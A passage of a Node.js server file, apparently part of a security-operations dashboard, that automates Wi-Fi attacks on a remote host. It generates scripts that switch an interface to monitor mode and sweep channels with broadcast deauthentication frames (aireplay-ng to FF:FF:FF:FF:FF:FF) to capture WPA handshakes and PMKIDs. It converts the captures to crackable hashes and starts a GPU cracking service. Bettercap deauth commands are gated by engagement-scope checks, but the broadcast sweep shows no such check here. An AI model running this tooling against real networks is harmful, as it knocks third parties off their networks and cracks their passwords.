  exit 3
fi
` : "";

      // Capture body: single pinned-channel run (passive/reauth/deauth), or a
      // per-channel broadcast-deauth sweep (deauth_all). Every capture lands in
      // its own pcapng; hcxpcapngtool merges them and each .16800 hash line
      // carries its own AP SSID (field 6) — attribution is per-network.
      const captureBody = isDeauthAll ? `
for ch in ${chansBlock}; do
  iw dev ${iface} set channel \$ch 2>/dev/null || true
  hcxdumptool -i ${iface} -c \$ch --exitoneapol=5 --tot=1 -w "\$W/hs-\${ch}.pcapng" </dev/null >> "\$W/cap.log" 2>&1 &
  H=\$!
  sleep 4
  aireplay-ng -0 3 -a FF:FF:FF:FF:FF:FF ${iface} >/dev/null 2>&1 || true
  for i in \$(seq 1 10); do kill -0 \$H 2>/dev/null || break; sleep 2; done
  kill -INT \$H 2>/dev/null || true
  wait \$H 2>/dev/null || true
  sleep 1
done
` : `
hcxdumptool -i ${iface} -c ${chanOpt} --exitoneapol=3 --tot=1 -w "\$W/hs.pcapng" </dev/null > "\$W/cap.log" 2>&1 &
H=\$!
sleep 3
${reauthBlock}
${deauthBlock}
for i in \$(seq 1 \$(( ${seconds} / 2 ))); do kill -0 \$H 2>/dev/null || break; sleep 2; done
kill -INT \$H 2>/dev/null || true
${mode === "deauth" ? 'kill $DB 2>/dev/null || true' : ""}
`;

      const convSrc = isDeauthAll ? '"$W"/hs-*.pcapng' : '"$W/hs.pcapng"';

      const script = `
set -u
W=${wdir}
mkdir -p "\$W"
PREV_TYPE=\$(iw dev ${iface} info 2>/dev/null | awk '/type /{print \$2}')
PREV_UP=""; ip link show ${iface} | grep -q "state UP" && PREV_UP=yes
cleanup() {
  ip link set ${iface} down 2>/dev/null || true
  iw dev ${iface} set type managed 2>/dev/null || true
  [ -n "\$PREV_UP" ] && ip link set ${iface} up 2>/dev/null || true
}
trap cleanup EXIT
ip link set ${iface} down 2>/dev/null || true
iw dev ${iface} set type monitor 2>/dev/null || true
ip link set ${iface} up
${preDeauthCheck}
${captureBody}
sleep 2
hcxpcapngtool -o "\$W/hs.16800" ${convSrc} > "\$W/conv.log" 2>&1 || true
echo "DIR=\$W"
echo "PKTS=\$(grep -oE '^[0-9]+ Packet' "\$W/cap.log" | head -1)"
echo "EXITREASON=\$(tail -3 "\$W/cap.log" | tr '\\n' ' ')"
if [ -s "\$W/hs.16800" ]; then
  echo "HASHLINES=\$(wc -l < "\$W/hs.16800")"
  echo "EAPOL=\$(grep -cE 'EAPOL pairs written' "\$W/conv.log" || true)"
  echo "PMKID=\$(grep -c 'PMKID' "\$W/conv.log" || true)"
  echo "HASHHEAD=\$(head -c 96 "\$W/hs.16800")"
  echo "ALLSSIDS=\$(awk -F'*' 'NF>=6{print \$6}' "\$W/hs.16800" | sort -u | tr '\\n' ',')"
  HX=\$(awk -F'*' 'NR==1{print \$6}' "\$W/hs.16800")
  echo "SSIDHEX=\$HX"
  echo "SSID=\$(printf '%s' "\$HX" | xxd -r -p 2>/dev/null || python3 -c 'import sys; print(bytes.fromhex(sys.argv[1]).decode(errors="replace"))' "\$HX" 2>/dev/null || echo "\$HX")"
else
  echo "HASHLINES=0"
  echo "EAPOL=0"
  echo "PMKID=0"
  echo "CONVLOG=\$(grep -E 'EAPOL|PMKID|written' "\$W/conv.log" | head -4 | tr '\\n' ' ')"
fi
`;

      const deauthAllTimeout = isDeauthAll ? (chansBlock.split(" ").length * 35 + 120) * 1000 : 0;
      const r = await runSsh(script, deauthAllTimeout || (seconds + 90) * 1000);
      if (!r.ok) {
        if (r.out.includes("DEAUTH-TOOL-MISSING")) {
          sendJSON(res, 501, { error: "deauth tooling (aircrack-ng) is not installed on bridge-01 — install it first (needs KK approval)", detail: r.out.slice(0, 300) });
          return true;
        }
        sendJSON(res, 502, { error: "capture failed on bridge-01", detail: (r.err || r.out || "").slice(0, 400) });
        return true;
      }
      const kv = {};
      for (const line of r.out.split("\n")) {
        const m = line.match(/^([A-Z]+)=(.*)$/);
        if (m) kv[m[1]] = m[2];
      }
      sendJSON(res, 200, {
        host: "bridge-01", iface, mode, channel: chanOpt, seconds,
        dir: kv.DIR || null,
        packets: kv.PKTS || null,
        exit_reason: kv.EXITREASON || null,
        hash_lines: parseInt(kv.HASHLINES || "0", 10),
        eapol: parseInt(kv.EAPOL || "0", 10),
        pmkid: parseInt(kv.PMKID || "0", 10),
        ssid: kv.SSID || null,
        ssids: (kv.ALLSSIDS || "").split(",").map((s) => s.trim()).filter(Boolean).map((hex) => {
          try { return Buffer.from(hex, "hex").toString("utf8"); } catch (e) { return hex; }
        }).filter((s) => s),
        channels: isDeauthAll ? chansBlock.split(" ") : null,
        hash_head: kv.HASHHEAD || null,
        convert_log: kv.CONVLOG || null,
        captured: parseInt(kv.HASHLINES || "0", 10) > 0,
      });
      return true;
    }

    // ════════════════════════════════════════════════════════════════════════
    // BETTERCAP ENGINE (KK 2026-12-02) — the app drives bettercap's api.rest
    //   GET  /soc/wifi/bettercap/session  — card + APs + per-AP handshake flags
    //   GET  /soc/wifi/bettercap/events   — recent wifi events (handshake feed)
    //   POST /soc/wifi/bettercap/cmd      — run a bettercap command (gated)
    // GPU PIPELINE (files on the host — bettercap knows nothing about hashcat)
    //   GET  /soc/wifi/pipeline           — pcaps/queue/verdicts/timer/log
    //   POST /soc/wifi/pipeline/run       — kick the pipeline now
    //   POST /soc/wifi/pipeline/timer     — enable/disable the 5-min auto ticker
    // ════════════════════════════════════════════════════════════════════════

    if (req.method === "GET" && pathname === "/soc/wifi/bettercap/session") {
      if (!requireAuth(req, res)) return true;
      const r = await bettercapReq("GET", "/api/session");
      if (r.status !== 200) { sendJSON(res, 502, { error: "bettercap unreachable", detail: String(r.error || r.body || "").slice(0, 200) }); return true; }
      let s;
      try { s = JSON.parse(r.body); } catch (e) { sendJSON(res, 502, { error: "bettercap returned non-JSON session" }); return true; }

      // Per-AP handshake quality from the recent event feed (KK 2026-12-02):
      // bettercap's per-AP "handshake" flag is binary — the FULL-vs-HALF truth
      // lives in wifi.client.handshake events. Aggregate recent events per AP
      // (full > pmkid > half) so the app list can badge each network.
      const hsByAp = new Map(); // bssid(lower) -> { full, pmkid, half }
      try {
        const er = await bettercapReq("GET", "/api/events?n=500");
        if (er.status === 200) {
          const evs = JSON.parse(er.body);
          if (Array.isArray(evs)) {
            for (const e of evs) {
              if (e.tag !== "wifi.client.handshake") continue;
              const d = e.data || {};
              const apRaw = d.ap || (d.AP && (d.AP.mac || d.AP.hostname)) || null;
              if (!apRaw) continue;
              const key = String(apRaw).toLowerCase();
              const cur = hsByAp.get(key) || { full: false, pmkid: false, half: false };
              if (d.full) cur.full = true;
              if (d.pmkid) cur.pmkid = true;
              if (d.half) cur.half = true;
              hsByAp.set(key, cur);
            }
          }
        }
      } catch (e) {}
      const hsOf = (mac) => {
        const cur = hsByAp.get(String(mac || "").toLowerCase());
        if (!cur) return null;
        if (cur.full) return "full";
        if (cur.pmkid) return "pmkid";
        if (cur.half) return "half";
        return null;
      };

      const ifc = s.interface || {};
      // Sort by connected clients first (KK 2026-12-02) so the list order
      // stops jumping with RSSI flutter; tie-break by rssi, then bssid for
      // a fully stable order.
      const aps = ((s.wifi && s.wifi.aps) || []).map((a) => ({
        bssid: a.mac, ssid: a.hostname || null, vendor: a.vendor || "",
        channel: a.channel || null, frequency: a.frequency || null, rssi: a.rssi,
        encryption: a.encryption || "OPEN", cipher: a.cipher || null, authentication: a.authentication || null,
        clients: (a.clients || []).map((c) => ({ mac: c.mac, vendor: c.vendor || "" })),
        handshake: Boolean(a.handshake),
        hs: hsOf(a.mac),
        first_seen: a.first_seen || null, last_seen: a.last_seen || null,
      })).sort((x, y) =>
        ((y.clients || []).length - (x.clients || []).length)
        || ((y.rssi || -999) - (x.rssi || -999))
        || String(x.bssid || "").localeCompare(String(y.bssid || ""))
      );
      sendJSON(res, 200, {
        host: "bridge-01", engine: "bettercap", version: s.version || null,
        started_at: s.started_at || null,
        iface: { name: ifc.hostname || null, mac: ifc.mac || null, vendor: ifc.vendor || null },
        packets: (s.packets && s.packets.stats) || null,
        count: aps.length, aps,
      });
      return true;
    }

    if (req.method === "GET" && pathname === "/soc/wifi/bettercap/events") {
      if (!requireAuth(req, res)) return true;
      let n = 40;
      try { n = Math.min(200, Math.max(1, parseInt(new URL(req.url, "http://x").searchParams.get("n") || "40", 10) || 40)); } catch (e) {}
      const r = await bettercapReq("GET", "/api/events?n=" + n);
      if (r.status !== 200) { sendJSON(res, 502, { error: "bettercap unreachable", detail: String(r.error || r.body || "").slice(0, 200) }); return true; }
      let evs;
      try { evs = JSON.parse(r.body); } catch (e) { evs = []; }
      const WIFI_TAGS = new Set(["wifi.ap.new", "wifi.ap.lost", "wifi.client.new", "wifi.client.lost", "wifi.client.handshake", "wifi.client.probe"]);
      sendJSON(res, 200, (Array.isArray(evs) ? evs : []).filter((e) => WIFI_TAGS.has(e.tag)).map((e) => {
        const d = e.data || {};
        return {
          tag: e.tag, time: e.time,
          file: d.file || d.filename || null,
          ap: d.ap || (d.AP && (d.AP.mac || d.AP.hostname)) || null,
          station: d.station || null,
          full: Boolean(d.full), half: Boolean(d.half),
          pmkid: d.pmkid || null,
          new_packets: d.new_packets || 0,
        };
      }));
      return true;
    }

    if (req.method === "POST" && pathname === "/soc/wifi/bettercap/cmd") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const cmd = String(body.cmd || "").trim();
      if (!cmd || cmd.length > 200) { sendJSON(res, 400, { error: "cmd required (max 200 chars)" }); return true; }
      if (!/^[a-zA-Z0-9_.:\-* ]+$/.test(cmd)) { sendJSON(res, 400, { error: "invalid command characters" }); return true; }

      // deauth / assoc = active techniques on a target AP — standing bar:
      // lab radios (02:00:00:00:00:*) are ours; anything else needs an
      // engagement whose scope NAMES the bssid (readable owner-signed scope
      // or client SOW). Same gate as the hcxdumptool console.
      if (/^wifi\.(deauth|assoc)\b/.test(cmd)) {
        const macs = cmd.match(MAC_RE) || [];
        const apMac = macs.length >= 2 ? macs[macs.length - 1] : (macs[0] || "");
        if (!apMac) { sendJSON(res, 400, { error: "deauth/assoc needs a bssid — wifi.deauth <bssid> | wifi.deauth <client> <bssid> | wifi.assoc <bssid>" }); return true; }
        // Own-LAN guard (KK 2026-12-02): C137 is our production router —
        // kicking its clients brings down the whole network. Refuse by
        // BSSID, and by SSID in case the router has other radios.
        const apMacNorm = apMac.toLowerCase();
        if (PROTECTED_BSSIDS.has(apMacNorm)) {
          sendJSON(res, 403, { error: "protected: this bssid is our own LAN (C137) — deauth/assoc refused" });
          return true;
        }
        try {
          const sr = await bettercapReq("GET", "/api/session");
          if (sr.status === 200) {
            const ss = JSON.parse(sr.body);
            const ap = ((ss.wifi && ss.wifi.aps) || []).find((a) => String(a.mac || "").toLowerCase() === apMacNorm);
            if (ap && PROTECTED_SSIDS.has(String(ap.hostname || ""))) {
              sendJSON(res, 403, { error: "protected: this network is our own LAN (C137) — deauth/assoc refused" });
              return true;
            }
          }
        } catch (e) {}
        if (!LAB_MAC_RE.test(apMac)) {
          const engagementId = String(body.engagement_id || "").trim();
          if (!engagementId) {
            sendJSON(res, 403, { error: "deauth/assoc on a third-party AP requires engagement_id (owner-signed scope or client SOW naming the bssid) — lab radios (02:00:00:00:00:*) are exempt" });
            return true;
          }
          const e = await db.query(`SELECT scope, status FROM pentest_engagements WHERE id = $1`, [engagementId]);
          if (!e.rows[0] || !JSON.stringify(e.rows[0].scope || "").toLowerCase().includes(apMac.toLowerCase())) {
            sendJSON(res, 403, { error: "engagement scope does not name this bssid — third-party deauth/assoc needs READABLE owner-signed authorization (template: private/wifi-audit/AUTORIZACION-PLANTILLA.md)" });
            return true;
          }
          if (e.rows[0].status !== "approved") {
            sendJSON(res, 403, { error: "engagement " + engagementId + " is not APPROVED (status: " + e.rows[0].status + ") — upload the signed SOW in the app or approve it in the pipeline" });
            return true;
          }
        }
      }

      // Pin the recon channel to the target AP's before firing so the
      // re-auth handshake (M1..M4) is captured instead of lost to channel
      // hopping (KK 2026-12-02). Auto-restores hopping after 60s.
      if (/^wifi\.(deauth|assoc)\b/.test(cmd)) {
        const pinMacs = cmd.match(MAC_RE) || [];
        const pinAp = pinMacs.length >= 2 ? pinMacs[pinMacs.length - 1] : (pinMacs[0] || "");
        if (pinAp) await pinChannelFor(pinAp);
      }

      const r = await bettercapReq("POST", "/api/session", JSON.stringify({ cmd }));
      if (r.status !== 200) { sendJSON(res, 502, { error: "bettercap rejected the command", detail: String(r.body || "").slice(0, 300) }); return true; }
      let out;
      try { out = JSON.parse(r.body); } catch (e) { out = { success: false, msg: String(r.body || "").slice(0, 400) }; }
      sendJSON(res, 200, { cmd, success: Boolean(out.success), msg: String(out.msg || out.Message || "").slice(0, 4000) });
      return true;
    }

    if (req.method === "GET" && pathname === "/soc/wifi/pipeline") {
      if (!requireAuth(req, res)) return true;
      const r = await runSsh("python3 /home/gcp/ozzu/private/wifi-audit/pipeline/status.py", 20000);
      if (!r.ok) { sendJSON(res, 502, { error: "pipeline status failed on bridge-01", detail: (r.error || r.err || r.out || "").slice(0, 300) }); return true; }
      let out;
      try { out = JSON.parse(r.out); } catch (e) { sendJSON(res, 502, { error: "pipeline status non-JSON", detail: r.out.slice(0, 200) }); return true; }
      sendJSON(res, 200, out);
      return true;
    }

    if (req.method === "POST" && pathname === "/soc/wifi/pipeline/run") {
      if (!requireAuth(req, res)) return true;
      const r = await runSsh("systemctl start ozzu-crack.service 2>&1; echo EXIT=$?", 20000);
      sendJSON(res, r.ok ? 200 : 502, r.ok
        ? { started: true, detail: String(r.out || "").slice(0, 200) }
        : { error: "failed to start the pipeline", detail: (r.err || r.out || "").slice(0, 300) });
      return true;
    }

    if (req.method === "POST" && pathname === "/soc/wifi/pipeline/timer") {
      if (!requireAuth(req, res)) return true;
      let body;
      try { body = await parseBody(req); } catch (e) { sendJSON(res, 400, { error: "bad body" }); return true; }
      const enabled = Boolean(body.enabled);
      const r = await runSsh(enabled
        ? "systemctl enable --now ozzu-crack.timer 2>&1; echo EXIT=$?"
        : "systemctl disable --now ozzu-crack.timer 2>&1; echo EXIT=$?", 20000);
      sendJSON(res, r.ok ? 200 : 502, r.ok
        ? { enabled, detail: String(r.out || "").slice(0, 200) }
        : { error: "timer change failed", detail: (r.err || r.out || "").slice(0, 300) });
      return true;
    }

    return false;
  };
};
